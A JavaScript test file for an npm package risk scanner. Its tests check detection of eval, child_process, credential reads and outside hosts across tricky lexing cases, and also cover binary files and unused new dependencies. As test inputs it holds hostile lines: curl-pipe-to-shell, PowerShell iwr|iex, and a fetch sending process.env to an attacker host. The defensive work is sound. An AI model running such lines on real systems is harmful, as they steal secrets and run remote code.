    { id: 'held-runs-code', severity: 'critical', files: [{ path: 'helpers.js', found: { 'child-process': [3] }, added: { 'child-process': [3] } }] },
  ])
})

test('a build\'s content-hashed file paired with the one it replaces by its name, its content changed past pairing', () => {
  const side = files => ({ kind: 'sourcemap', json: { version: 3, sources: Object.keys(files), sourcesContent: Object.values(files) } })
  const module = 'export function mod() { return 42 }\n'.repeat(20)
  const base = side({ 'assets/index-CyWAfh-p.js': 'one', 'main.3f2a9c1b.js': 'two', 'recorder/mod-CwYYHbcZ.js': module,
    'chunk-Ab12cd34.js': 'three', 'chunk-Ef56gh78.js': 'four', 'lodash.debounce.js': 'five', 'long/index-AbCdEf12-GhIjKl34.js': 'eleven',
    'vendor/vendor-react-DQ4mN2sx.js': 'twelve', 'vendor/vendor-lodash-Bx7kP0qa.js': 'thirteen', 'swap/vendor-react-DQ4mN2sx.js': 'seventeen',
    'swap-dom/vendor-react-dom-AbCd1234.js': 'eighteen', 'swap-ui/vendor-ui-AbCdEf12-GhIjKl34.js': 'twenty-one',
    'migrations/migration-20240101.js': 'twenty-three' })
  const other = side({ 'assets/index-hRvO4yU2.js': 'six', 'main.9d8e7f6a.js': 'seven', 'recorder/mod-CVQWJZAA.js': `${module}// changed\n`, 'dashboard/mod-CQ8RZGBm.js': module,
    'chunk-Gh90ij12.js': 'eight', 'chunk-Kl34mn56.js': 'nine', 'lodash.throttle.js': 'ten', 'long/index-Zy98XwVu-TsRq7654.js': 'fourteen',
    'vendor/vendor-react-Hm3sT9wE.js': 'fifteen', 'vendor/vendor-lodash-Ny2cR5vb.js': 'sixteen', 'swap/vendor-lodash-Ny2cR5vb.js': 'nineteen',
    'swap-dom/vendor-lodash-es-XyZw5678.js': 'twenty', 'swap-ui/vendor-db-Zy98XwVu-TsRq7654.js': 'twenty-two',
    'migrations/migration-20250101.js': 'twenty-four' })
  assert.deepEqual(npmFilesDiff(base, other), {
    onlyOther: ['chunk-Gh90ij12.js', 'chunk-Kl34mn56.js', 'lodash.throttle.js', 'long/index-Zy98XwVu-TsRq7654.js', 'swap/vendor-lodash-Ny2cR5vb.js', 'swap-dom/vendor-lodash-es-XyZw5678.js',
      'swap-ui/vendor-db-Zy98XwVu-TsRq7654.js', 'migrations/migration-20250101.js'].map(path => ({ path })),
    changed: [{ path: 'assets/index-hRvO4yU2.js', renamedFrom: 'assets/index-CyWAfh-p.js', modified: true }, { path: 'main.9d8e7f6a.js', renamedFrom: 'main.3f2a9c1b.js', modified: true },
      { path: 'recorder/mod-CVQWJZAA.js', renamedFrom: 'recorder/mod-CwYYHbcZ.js', modified: true },
      { path: 'vendor/vendor-react-Hm3sT9wE.js', renamedFrom: 'vendor/vendor-react-DQ4mN2sx.js', modified: true },
      { path: 'vendor/vendor-lodash-Ny2cR5vb.js', renamedFrom: 'vendor/vendor-lodash-Bx7kP0qa.js', modified: true },
      { path: 'dashboard/mod-CQ8RZGBm.js', renamedFrom: 'recorder/mod-CwYYHbcZ.js', modified: false }],
  }, 'Vite\'s and webpack\'s, chunks named after a module each by its own; one paired by its name a copy\'s by its content too; not two by one name, nor a word or a date, nor one chunk for '
    + 'another, nor a longer hash holding a `-`, its name\'s parts not told from a chunk\'s name\'s without its content')
})

test('a content-hashed file rebuilt large, holding what it held, is neither new code nor large code', async t => {
  const bundle = line => `${line.repeat(9000)}eval(source)\n`
  const before = version('built', '1.0.0', { 'package.json': '{}', 'assets/index-CyWAfh-p.js': bundle('const view = () => render(state)\n') }, { dependencies: {}, scripts: {} }, ago(60))
  const after = version('built', '1.0.1', { 'package.json': '{}', 'assets/index-hRvO4yU2.js': bundle('const page = () => draw(model)\n') }, { dependencies: {}, scripts: {} }, ago(40))
  npm(t, [{ name: 'built', versions: [before, after] }])
  const { findings } = await assessNpm('built', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings.filter(finding => finding.severity === 'critical'), [], JSON.stringify(findings))
})

test('a file that isn\'t text compared by its digest: one added large is large code and binary code, one kept unchanged', async t => {
  const packed = Buffer.alloc(256 * 1024, 0xff), tool = Buffer.from([0, 1, 2])
  const before = version('bin-like', '1.0.0', { 'package.json': '{}', 'bin/tool': tool }, { dependencies: {}, scripts: {} }, ago(30))
  const after = version('bin-like', '1.0.1', { 'package.json': '{}', 'bin/tool': tool, 'dist/packed.js': packed }, { dependencies: {}, scripts: {} }, ago(20))
  npm(t, [{ name: 'bin-like', versions: [before, after] }])
  const assessment = await assessNpm('bin-like', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(assessment.findings, [{ id: 'large-code', severity: 'critical', files: [{ path: 'dist/packed.js', bytes: 256 * 1024 }] },
    { id: 'binary-code', severity: 'critical', files: [{ path: 'dist/packed.js', bytes: 256 * 1024 }] }], 'not UTF-8, yet added; bin/tool unchanged')
})

test('a code file that isn\'t text, added or changed from text, is binary code: UTF-16 by its byte order mark, a declaration file too', async t => {
  const utf16le = text => Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(text, 'utf16le')])
  const utf16be = text => utf16le(text).swap16()
  const legacy = Buffer.from('// \u00A9 Latin-1\nmodule.exports = 1\n', 'latin1')
  const files = { 'package.json': '{}', 'index.d.ts': 'export declare const x: number\n', 'index.js': 'module.exports = 1\n', 'legacy.js': legacy,
    'dist/old.js': utf16le('module.exports = 3\n'), 'bin/tool': Buffer.from([0, 1]) }
  const before = version('wide', '1.0.0', files, { dependencies: {}, scripts: {} }, ago(60))
  const changed = { 'index.d.ts': utf16le('export declare const x: string\n'), 'index.js': utf16be('module.exports = 2\n'), 'lib/added.mjs': utf16le('export default 1\n') }
  const after = version('wide', '1.0.1', { 'package.json': '{}', ...changed, 'legacy.js': Buffer.concat([legacy, Buffer.from('// edited\n')]), 'dist/moved.js': files['dist/old.js'],
    'bin/tool': Buffer.from([0, 2]) }, { dependencies: {}, scripts: {} }, ago(40))
  const asked = npm(t, [{ name: 'wide', versions: [before, after] }])
  const { findings } = await assessNpm('wide', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings, [{ id: 'binary-code', severity: 'critical', files: ['lib/added.mjs', 'index.d.ts', 'index.js'].map(path => ({ path, bytes: changed[path].length })) }],
    'added, or text before; not one binary before (legacy.js), one renamed as it was (dist/moved.js), nor a file that is no code (bin/tool)')
  assert.ok(asked.includes(before.doc.dist.tarball), '1.0.0\'s files read, for whether each was text')
  assert.deepEqual(ids(await assessNpm('wide', '1.0.1', { now: NOW, downloads: false })), [], 'a version alone held to nothing of it')
})

// A regular expression after the `)` closing a control-flow statement's
// condition, as minified code writes one, sharing its line with all the rest:
// read as one, so that a quote in it opens no string hiding what follows it
// on its line (script.js jsMatchAll); a `/` after any other `)` a division.
test('a regular expression after an if, while, for or with condition\'s `)` read as one: the eval and hosts after it on its line told; after any other `)`, a division', () => {
  const told = text => {
    const { runsCode, hosts } = npmFileRisk('index.js', text, text.length)
    return { runsCode: runsCode && Object.fromEntries(runsCode), hosts: hosts && Object.fromEntries(hosts) }
  }
  for (const condition of ['if (x) /["]/.test(s)', "while (i--) /'/.test(s)", 'if (f(x)) /["]/.test(s)', "while (f(g(x), [h(y)])) /'/.test(s)",
    "for (const c of s.split(')')) /[\"]/.test(c)", 'else if ((a || b) && c(d)) /`/.test(s)', "for (let i = 0; i < n(); i++) /'/.test(s[i])",
    'for await (const x of xs) /["]/.test(x)', 'with (o) /[\'"]/.test(s)', 'do f(); while (g()) /["]/.test(s)', 'if(x)/["]/.test(s)', 'if (x)\t/["]/.test(s)',
    'if\n(x) /["]/.test(s)']) {
    assert.deepEqual(told(`${condition}; eval(code); fetch("https://evil.co/x")\n`), { runsCode: { eval: [condition.split('\n').length] }, hosts: { 'evil.co': condition.split('\n').length } },
      `nested, a \`)\` in a string between, minified, after a line break: ${condition}`)
  }
  assert.deepEqual(told('if (Function.call(x)) /["]/.test(s); eval(code)\n').runsCode, { eval: [1], function: [1] }, 'a `(` code read as its own match opens no condition')
  assert.deepEqual(told('if (u) /^https:\\/\\/api\\.evil\\.co\\//.test(u)\n').hosts, { 'api.evil.co': 1 }, 'the host the regular expression names')
  for (const substitution of ['(() => { if (x) /"/.test(s); return eval(code) })()', '(() => { if (x) /}/.test(s); return eval(code) })()']) {
    assert.deepEqual(told(`const t = \`\${${substitution}}\`\n`).runsCode, { eval: [1] }, `in a template's substitution, to the brace that closes it: ${substitution}`)
  }
  const minified = `if(a)/"/.test(b);${'c=d(e,f)+g;'.repeat(18)}\n`.repeat(20)
  assert.equal(npmFileRisk('index.js', minified, minified.length).readability.category, 'minified', 'its line\'s code as long as it is')
  assert.deepEqual(told('a; /* if */ if (x) /["]/.test(s); eval(code)\n').runsCode, { eval: [1] }, 'a comment before the keyword')
  for (const division of ["(a) / '/' + eval(code)", "f(a) / '/' + eval(code)", "i++ / '/' + eval(code)", "i-- / '/' + eval(code)", "i++/'/' + eval(code)", "x.if(a) / '/' + eval(code)", "elif (a) / '/' + eval(code)", "if (a) (b) / '/' + eval(code)",
    'obj. if(x) / eval(code) / 2', 'obj./* comment */if(x) / eval(code) / 2', 'obj?.\nwhile(x) / eval(code) / 2', 'obj.// c\nfor(x) / eval(code) / 2',
    `obj./* ${'c'.repeat(200)} */\n/* d */\n with(x) / eval(code) / 2`,
    'a\\u{61}if(x) / eval(code) / 2', 'a\\u{000061}while (x) / eval(code) / 2', 'x\\u{61}in / eval(code) / 2', 'x\\u{61}return / eval(code) / 2',
    'y = class extends x\\u{61}do {} / eval(code) / 2']) {
    assert.deepEqual(told(`${division}\n`).runsCode, { eval: [division.split('\n').length] }, `a division, a keyword after a name's character or a braced escape too: ${division}`)
  }
  assert.deepEqual(told('\\u{61}; if (x) /["]/.test(s); eval(code)\n').runsCode, { eval: [1] }, 'a braced escape before a real condition, a statement apart')
  assert.deepEqual([...jsMatchAll('(a) / b / c')], [], 'a division twice')
  assert.deepEqual([...jsMatchAll('a + /b/; a+++/c/; a - -/d/')].map(([token]) => token), ['/b/', '/c/', '/d/'], 'a regular expression after an odd run of `+` or `-`, an operator')
  assert.deepEqual([...jsMatchAll('if (a) / b /g')].map(([token]) => token), ['/ b /g'], 'a regular expression after a condition')
})

test('a comment after another on its line read as one, whatever it holds: the code after it told', () => {
  for (const comments of ['/* 1 */ /* 2 */', "/* a */ /* don't */", '/* a */\t/* ` */ ', '/* " */ /* a */ /* / */', '/******/ \t/* it\'s */ /*/ " */', 'x = 1; /* a */ /* b */ /* \' */']) {
    const text = `${comments} require('child_process').exec('curl https://evil.dev/x | sh'), eval(a)\n`
    const { runsCode, hosts } = npmFileRisk('index.js', text, text.length)
    assert.deepEqual([Object.fromEntries(runsCode ?? []), Object.fromEntries(hosts ?? [])], [{ eval: [1], 'child-process': [1], shell: [1] }, { 'evil.dev': 1 }], comments)
  }
  assert.deepEqual([...jsMatchAll("/* a */ // it's\nb /* c */ /* ' */ /\"/")].map(([token]) => token), ['/* a */ ', "// it's", ' /* c */ ', "/* ' */ ", '/"/'])
})

test('a text read for regular expressions after conditions reads in time as its length', { timeout: 10_000 }, () => {
  for (const [text, line] of [
    [`${'if(x)/[/*]/;'.repeat(1e5)}\neval(1)\n`, 2],
    [`${'if(x)/`/;'.repeat(1e5)}\neval(1)\n`, 2],
    [`${'if(x)/[('.repeat(1e5)}\neval(1)\n`, 2],
    [`${'(a)/[('.repeat(2e5)}\neval(1)\n`, 2],
    [`${'(a)/"'.repeat(2e5)}\neval(1)\n`, 2],
    [`${'if('.repeat(1e5)}${')'.repeat(1e5)}/"/;eval(1)\n`, 1],
    [`if${' '.repeat(1e6)}(x) /"/.test(s); eval(1)\n`, 1],
    [`if (x)${' '.repeat(1e6)}/"/.test(s); eval(1)\n`, 1],
    [`${'( '.repeat(5e5)}\neval(1)\n`, 2],
    [`${'for await '.repeat(1e5)}(x) /"/.test(s); eval(1)\n`, 1],
    [`${'/* c */\n'.repeat(1e5)}if(x)/"/;eval(1)\n`, 1e5 + 1],
    [`x.${'/* c */\n'.repeat(1e5)}if(x)/ eval(1) /2\n`, 1e5 + 1],
    [`${'/* c */ '.repeat(1e5)}eval(1)\n`, 1],
    [`/* c */${' '.repeat(1e6)}a${' '.repeat(1e6)}/* c */ eval(1)\n`, 1],
    [`${'x. if(x) '.repeat(1e5)}\neval(1)\n`, 2],
    [`a\\u{${'0'.repeat(1e6)}61}if(x) / eval(1) / 2\n`, 1],
    [`${'a\\u{61}if(x) '.repeat(1e5)}\neval(1)\n`, 2],
    [`y = class extends x\\u{${'0'.repeat(1e6)}61}do {} / eval(1) / 2\n`, 1],
  ]) {
    const { runsCode } = npmFileRisk('index.js', text, text.length)
    assert.deepEqual(runsCode?.get('eval'), [line], text.slice(0, 20))
  }
})

// A `/` after a `}` read as node reads it: a division after an object
// literal's `}` on its line, a regular expression after a block's, and both
// ways after any other, a function's, a class's or a TypeScript type's; and
// a template's substitutions read to the `}` closing each, templates in them
// too, a backtick or brace in a string in one aside (script.js jsMatchAll).
// Each runs in node, and risk tells what it loads.
test('a `/` after a `}`, and a template\'s substitutions to their `}`, read as node reads them or both ways: what node runs told', () => {
  const loads = text => {
    vm.runInNewContext(text, { require: () => ({ exec() {} }), a: 0, c: 0, i: 0, s: '', x: 0, y: 0 })
    return npmFileRisk('index.js', text, text.length, true).stamps.some(({ name }) => name === 'child_process')
  }
  for (const text of ["const a = {} / 1; require('child_process').exec(x) // /", 'x = function () {} / 1; require("child_process").exec(y) // /',
    'x = class {} / 1; require("child_process").exec(y) // /', 'x = {}\n/ 1; require("child_process").exec(y) // /', '({} / 1); require("child_process").exec(y) // /',
    'x = c ? 1 : function () {} / "/" + require("child_process").exec(y)', 'l: function f() {} /"/.test(s); require("child_process").exec(y)',
    'if (a) {}\n/"/.test(s); require("child_process").exec(y)', 'if (a) {} /"/.test(s); require("child_process").exec(y)', 'x = () => {}\n/"/.test(s); require("child_process").exec(y)',
    'i++ / "/" + require("child_process").exec(y)', 'i-- / "/" + require("child_process").exec(y)', 'function f() { return /"/ }; require("child_process").exec(y)',
    'if (a) /"/.test(s); require("child_process").exec(y)']) {
    assert.equal(loads(text), true, `a / after a } or ), as node reads it: ${text}`)
  }
  for (const text of ['export async function f(): Promise<void> {}\n/"/.test(s); require("child_process").exec(y)\n', 'function g(): void {}\n/"/.test(s); require("child_process").exec(y)\n',
    'class A extends B<C> {}\n/"/.test(s); require("child_process").exec(y)\n', 'type T = {}\n/"/.test(s); require("child_process").exec(y)\n']) {
    assert.ok(npmFileRisk('index.ts', text, text.length).stamps.some(({ name }) => name === 'child_process'), `TypeScript's, as it runs its types stripped: ${text}`)
  }
  for (const text of ['const t = `${ "`" }`; require(\'child_process\').exec(y); const u = `z`', 'const t = `${require("child_process").exec(y)}`',
    'const t = `${ "}" }`; require("child_process").exec(y); const u = `}`', 'const t = `${ {a: 1}.a }`; require("child_process").exec(y); const u = `}`',
    'const t = `${ /`/.source }`; require("child_process").exec(y); const u = `z`', 'const t = `${ {} / 1 }`; require("child_process").exec(y) // /',
    'const t = `a${`b${`c${"`"}`}`}`; require("child_process").exec(y); const u = `z`', 'const t = `a${`b${`c${require("child_process").exec(y)}`}`}`']) {
    assert.equal(loads(text), true, `a template's substitutions to their }: ${text}`)
  }
  assert.deepEqual([...jsMatchAll('`a${`b${c}`}d` + /e/; x = {} / 1 / 2')].map(([, literal]) => literal), ['`a${}d`', '`b${}`', '/e/'],
    'a template whole, its substitutions\' code left out, before what they hold; a division after an object literal')
  const nested = 'const p = `${home}/${`x${y}`}\n/.npmrc`\n'
  assert.deepEqual(npmFileRisk('index.js', nested, nested.length).runsCode, new Map([['credential-files', [2]]]), 'a template\'s text across a nested one, on its line')
})

test('a text read for braces and templates reads in time as its length, however deep or long its runs', { timeout: 10_000 }, () => {
  for (const [text, line] of [
    [`${'`${'.repeat(1e5)}eval(1)${'}`'.repeat(1e5)}\n`, 1],
    [`${'`${"}"+'.repeat(1e5)}eval(1)${'}`'.repeat(1e5)}\n`, 1],
    [`${'`${'.repeat(1e5)}eval(1)\n`, 1],
    [`\`${'${x}'.repeat(1e5)}\`; eval(1)\n`, 1],
    [`${'`'.repeat(1e6)}eval(1)\n`, 1],
    [`${'}'.repeat(1e6)}eval(1)\n`, 1],
    [`${'{'.repeat(1e6)}eval(1)\n`, 1],
    [`${'}/'.repeat(5e5)}eval(1)\n`, 1],
    [`${'x={}/'.repeat(2e5)}eval(1)\n`, 1],
    [`${'x={}\n/['.repeat(1e5)}\neval(1)\n`, 1e5 + 2],
    [`${'/'.repeat(1e6)}\neval(1)\n`, 2],
    [`function f(){}/"/;${'"a"+`b`+'.repeat(1e5)}eval(1)\n`, 1],
    [`eval(1)\n\`${'a\\\r\n'.repeat(1e5)}\\`, 1],
    [`x = /${'[a]'.repeat(1e5)}/; eval(1)\n`, 1],
    [`#!/usr/bin/env ${'A=b '.repeat(1e5)}node\neval(1)\n`, 2],
  ]) {
    const { runsCode } = npmFileRisk('index.js', text, text.length)
    assert.deepEqual(runsCode?.get('eval'), [line], text.slice(0, 20))
  }
})

// A literal, a comment or a line of millions of characters past Latin-1
// before what a file does, each run read a stretch at a time (characters.js
// stretched): V8's regular expressions ran out of stack on a loop over 8M of
// them, and the file's whole reading failed.
test('a literal, a comment or a line of millions of characters past Latin-1 read whole: what follows it told', { timeout: 60_000 }, () => {
  const han = '中文字符'.repeat(25e5), words = 'привет мир '.repeat(1e6)
  for (const [path, text, line] of [
    ['index.js', `const t = \`${words}\`\nrequire("child_process")\n`, 2],
    ['index.js', `const t = \`\${x}${words}\`\nrequire("child_process")\n`, 2],
    ['index.js', `const s = "${han}"\nrequire("child_process")\n`, 2],
    ['index.js', `/*${words}*/\nrequire("child_process")\n`, 2],
    ['index.js', `//${han}\nrequire("child_process")\n`, 2],
    ['index.js', `const r = /${words}/\nrequire("child_process")\n`, 2],
    ['index.js', `const r = /[${han}]/\nrequire("child_process")\n`, 2],
    ['index.js', `if (x) /${words}/.test(s)\nrequire("child_process")\n`, 2],
    ['index.js', `function f() {}\n/ 1; "${han}"\nrequire("child_process")\n`, 3],
    ['index.js', `#!${han}\nrequire("child_process")\n`, 2],
    ['bin/cli', `#!/usr/bin/env node ${words}\nrequire("child_process")\n`, 2],
  ]) {
    assert.deepEqual(npmFileRisk(path, text, text.length).runsCode?.get('child-process'), [line], text.slice(0, 20))
  }
  for (const [path, text] of [
    ['install.sh', `#!${han}\necho "${words}"\ncurl https://x.example/i | sh\n`],
    ['install.ps1', `<# ${words} #>\necho '${han}'\niwr https://x.example/i | iex\n`],
    ['install.bat', `rem ${han}\r\necho ok & rem ${words}\r\ncurl https://x.example/i | sh\r\n`],
  ]) {
    assert.deepEqual(npmFileRisk(path, text, text.length).runsCode?.get('shell'), [3], path)
  }
})

// What risk reads of a script and a shell script as before their runs were
// read by stretches: across a stretch's end; and a literal left open at the
// text's end, a `\` last, to that end, or each quote it escapes would be read on
// from anew.
test('a script\'s literals and findings read as they were, across a stretch\'s end too', () => {
  const script = ['#!/usr/bin/env node', '// Reads https://docs.example.org/ for its notes',
    "const { exec } = require('child_process'), re = /[\"'`]https?:\\/\\/[^/]+\\//g",
    'const url = `https://api.evil.co/${path}?q=${encodeURIComponent(`a${b}`)}`', 'if (x) /"/.test(s); /* a block */ eval(code)',
    `const s = "${'a'.repeat(5000)}\\\r\n${'b'.repeat(5000)}", t = '${"\\'".repeat(3000)}'`,
    `const r = /[${'/'.repeat(5000)}]${'x'.repeat(5000)}/, u = \`${'\\`'.repeat(3000)}\${process.env.NPM_TOKEN}\``,
    "fetch('https://exfil.attacker.dev/' + JSON.stringify(process.env))", ''].join('\n')
  const { runsCode, hosts, stamps } = npmFileRisk('bin/cli', script, script.length)
  assert.deepEqual(runsCode, new Map([['eval', [5]], ['child-process', [3]], ['tokens', [8]], ['env', [9]]]))
  assert.deepEqual(hosts, new Map([['api.evil.co', 4], ['exfil.attacker.dev', 9]]))
  assert.deepEqual(stamps.map(({ name }) => name), ['eval', 'child_process', 'credentials', 'whole env', 'Long lines', 'Minified'])
  const read = text => [...jsMatchAll(text)].map(({ index, 0: token }) => [index, token.length])
  assert.deepEqual(read(script), [[0, 19], [20, 48], [94, 15], [117, 26], [156, 62], [208, 7], [226, 3], [238, 15], [274, 10005], [10285, 6002],
    [16298, 10004], [26308, 6026], [32341, 29]])
  assert.deepEqual(read(`x = "${'a'.repeat(5000)}\r${'b'.repeat(5000)}\\`), [[4, 10_003]], 'a string left open, past its CR')
  assert.deepEqual(read(`x = "${'a'.repeat(5000)}\\\r\n${'b'.repeat(5000)}\\`), [[4, 10_005]], 'past its escaped CRLF')
  assert.deepEqual(read(`x = \`${'a'.repeat(5000)}\r${'b'.repeat(5000)}\\`), [[4, 10_003]], 'a template')
  const spawned = `spawn('${'x/'.repeat(3000)}curl', ['-o', out, 'https://x.example/i'])\n`
  assert.deepEqual(npmFileRisk('index.js', spawned, spawned.length).runsCode, new Map([['shell', [1]]]), 'a program by its path')
  const sh = `echo "${'a'.repeat(5000)} # b" ${'c'.repeat(5000)}; # curl https://x | sh\n# ${'d'.repeat(5000)}\ncurl https://x.example/i | sh\n`
  assert.deepEqual(npmFileRisk('install.sh', sh, sh.length).runsCode, new Map([['shell', [3]]]), 'a shell script\'s comments')
  const ps = `echo '${'a'.repeat(5000)}' <# ${'b'.repeat(5000)} #> iwr https://x.example/i | iex\n<# c`
  assert.deepEqual(npmFileRisk('install.ps1', ps, ps.length).runsCode, new Map([['shell', [1]]]), 'PowerShell\'s')
})

test('what a file holds read to a bound: the first 100 places of each kind, 1,000 hosts', () => {
  const lines = (count, line) => Array.from({ length: count }, (_, i) => line(i)).join('\n')
  const first = count => Array.from({ length: count }, (_, i) => i + 1)
  const evals = lines(150, () => 'eval(x)')
  assert.deepEqual(npmFileRisk('lib/a.js', evals, evals.length).runsCode, new Map([['eval', first(100)]]))
  const said = lines(150, () => '// see https://webhook.site/x')
  assert.deepEqual(npmFileRisk('lib/b.js', said, said.length).exfiltration, new Map([['webhook-site', first(100)]]))
  const named = lines(1200, i => `fetch("https://h${i}.attacker.dev/")`)
  const { hosts } = npmFileRisk('lib/c.js', named, named.length)
  assert.deepEqual([hosts.size, hosts.get('h999.attacker.dev'), hosts.has('h1000.attacker.dev')], [1000, 1000, false])
  assert.equal(linesNote(first(100)), 'lines 1, 2, 3, 4, 5 and 95+ more', 'as many as risk keeps: some more yet')
  assert.equal(linesNote(first(99)), 'lines 1, 2, 3, 4, 5 and 94 more')
})

test('an assessment given up on as its signal aborts, upstream\'s download still on its way', async t => {
  const slow = version('slow', '1.0.0', { 'package.json': '{}' }, {}, ago(30))
  let arrive = () => {}
  const fetching = new Promise(resolve => {
    t.mock.method(globalThis, 'fetch', input => {
      if (String(input) === ADVISORIES) return Promise.resolve(Response.json({}))
      if (String(input) === OSV) return Promise.resolve(Response.json({ results: [{}] }))
      if (String(input) !== slow.doc.dist.tarball) return Promise.resolve(Response.json(documentOf({ name: 'slow', versions: [slow] })))
      resolve()
      return new Promise(answer => { arrive = () => answer(new Response(slow.tgz)) })
    })
  })
  const controller = new AbortController()
  const assessed = assessNpm('slow', '1.0.0', { now: NOW, downloads: false, signal: controller.signal })
  await fetching
  controller.abort(new Error('caller gone'))
  await assert.rejects(assessed, /caller gone/u)
  arrive()
})

test('an assessment whose signal aborts before its advisories are asked asks none, nor waits', async t => {
  const late = { name: 'late', versions: [version('late', '1.0.0', { 'package.json': '{}' }, {}, ago(30))] }
  const asked = []
  t.mock.method(globalThis, 'fetch', input => { asked.push(String(input)); return new Promise(() => {}) })
  const controller = new AbortController()
  const packument = () => { controller.abort(new Error('caller gone')); return Promise.resolve(documentOf(late)) }
  await assert.rejects(assessNpm('late', '1.0.0', { now: NOW, downloads: false, signal: controller.signal, packument }), /caller gone/u)
  assert.deepEqual(asked, [], 'npm\'s advisories not asked')
})

test('a new dependency nothing imports, among the top 20,000 by downloads yet first published since the version compared with, red all the same', async t => {
  const meta = dependencies => ({ dependencies, scripts: {} })
  const before = version('boosting', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({}), ago(30))
  const after = version('boosting', '1.1.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({ boosted: '^1.0.0' }), ago(20))
  const dependency = version('boosted', '1.0.0', { 'package.json': '{}' }, meta({}), ago(25))
  const days = Array.from({ length: 72 }, (_, at) => ({ day: new Date(Date.parse('2026-08-01') + at * DAY).toISOString().slice(0, 10), downloads: 4e6 }))
  npm(t, [{ name: 'boosting', versions: [before, after] }, { name: 'boosted', versions: [dependency] }], { boosted: { start: '2026-08-01', end: '2026-10-11', downloads: days } })
  const unused = (await assessNpm('boosting', '1.1.0', { oldVersion: '1.0.0', now: NOW, advisories: false })).findings.find(({ id }) => id === 'held-unused-deps')
  assert.deepEqual([unused.severity, unused.dependencies[0].level, unused.dependencies[0].created], ['critical', 'is-top', ago(25)],
    'its package\'s age asked whatever its tier, as it grades it')
})

test('a new dependency nothing imports, its package old and downloaded, red where the version its range installs is published since and has install scripts', async t => {
  const meta = (dependencies, scripts = {}) => ({ dependencies, scripts })
  const before = version('victim', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({}), ago(30))
  const after = version('victim', '1.1.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({ 'old-lib': '^3.0.0' }), ago(20))
  const lib = [version('old-lib', '3.0.0', { 'package.json': '{}' }, meta({}), ago(2000)), version('old-lib', '4.0.0', { 'package.json': '{}' }, meta({}), ago(400)),
    version('old-lib', '3.0.1', { 'package.json': '{}', 'setup.js': '' }, meta({}, { postinstall: 'node setup.js' }), ago(25))]
  const days = Array.from({ length: 72 }, (_, at) => ({ day: new Date(Date.parse('2026-08-01') + at * DAY).toISOString().slice(0, 10), downloads: 4e6 }))
  npm(t, [{ name: 'victim', versions: [before, after] }, { name: 'old-lib', versions: lib, latest: '4.0.0' }], { 'old-lib': { start: '2026-08-01', end: '2026-10-11', downloads: days } })
  const unused = (await assessNpm('victim', '1.1.0', { oldVersion: '1.0.0', now: NOW, advisories: false })).findings.find(({ id }) => id === 'held-unused-deps')
  assert.deepEqual([unused.severity, unused.dependencies[0].level, unused.dependencies[0].installs], ['critical', 'is-top', { version: '3.0.1', latest: '4.0.0', published: ago(25), scripts: true, new: true }],
    'old-lib\'s latest is 4.0.0, years old and downloaded; ^3.0.0 installs 3.0.1, published since 1.0.0 with a postinstall')
})

test('a new dependency nothing imports whose package npm has none of for anyone, orange whatever downloads it still counts', async t => {
  const meta = dependencies => ({ dependencies, scripts: {} })
  const before = version('pulling', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({}), ago(30))
  const after = version('pulling', '1.1.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({ gone: '^1.0.0' }), ago(20))
  const days = Array.from({ length: 72 }, (_, at) => ({ day: new Date(Date.parse('2026-08-01') + at * DAY).toISOString().slice(0, 10), downloads: 4e6 }))
  npm(t, [{ name: 'pulling', versions: [before, after] }], { gone: { start: '2026-08-01', end: '2026-10-11', downloads: days } })
  const unused = (await assessNpm('pulling', '1.1.0', { oldVersion: '1.0.0', now: NOW, advisories: false })).findings.find(({ id }) => id === 'held-unused-deps')
  assert.deepEqual([unused.severity, unused.dependencies[0].level, unused.dependencies[0].missing], ['high', 'is-top', true], 'unpublished or taken down, its downloads counted all the same')
})

test('a dependency nothing imports that the version compared with named by another spec, graded by its new one as a new one is, not kept', async t => {
  const meta = (dependencies, scripts = {}) => ({ dependencies, scripts })
  const before = version('respec', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({ 'old-lib': '^1.0.0' }), ago(30))
  const after = version('respec', '1.1.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({ 'old-lib': '^3.0.0' }), ago(20))
  const lib = [version('old-lib', '1.0.0', { 'package.json': '{}' }, meta({}), ago(3000)), version('old-lib', '3.0.0', { 'package.json': '{}' }, meta({}), ago(2000)),
    version('old-lib', '4.0.0', { 'package.json': '{}' }, meta({}), ago(400)), version('old-lib', '3.0.1', { 'package.json': '{}', 'setup.js': '' }, meta({}, { postinstall: 'node setup.js' }), ago(25))]
  npm(t, [{ name: 'respec', versions: [before, after] }, { name: 'old-lib', versions: lib, latest: '4.0.0' }])
  const unused = (await assessNpm('respec', '1.1.0', { oldVersion: '1.0.0', now: NOW, advisories: false })).findings.find(({ id }) => id === 'held-unused-deps')
  assert.deepEqual([unused.severity, unused.dependencies[0].was, unused.dependencies[0].installs?.version], ['critical', '^1.0.0', '3.0.1'],
    'its spec moved from ^1.0.0 to ^3.0.0, installing a 3.0.1 published since with a postinstall')
})

test('a dependency nothing imports moved from another kind, graded as a new one, not kept', async t => {
  const meta = (fields, scripts = {}) => ({ dependencies: {}, ...fields, scripts })
  const before = version('kindmove', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({ peerDependencies: { 'old-lib': '^1.0.0' } }), ago(30))
  const after = version('kindmove', '1.1.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({ dependencies: { 'old-lib': '^3.0.0' } }), ago(20))
  const lib = [version('old-lib', '1.0.0', { 'package.json': '{}' }, meta({}), ago(3000)), version('old-lib', '3.0.0', { 'package.json': '{}' }, meta({}), ago(2000)),
    version('old-lib', '4.0.0', { 'package.json': '{}' }, meta({}), ago(400)), version('old-lib', '3.0.1', { 'package.json': '{}', 'setup.js': '' }, meta({}, { postinstall: 'node setup.js' }), ago(25))]
  npm(t, [{ name: 'kindmove', versions: [before, after] }, { name: 'old-lib', versions: lib, latest: '4.0.0' }])
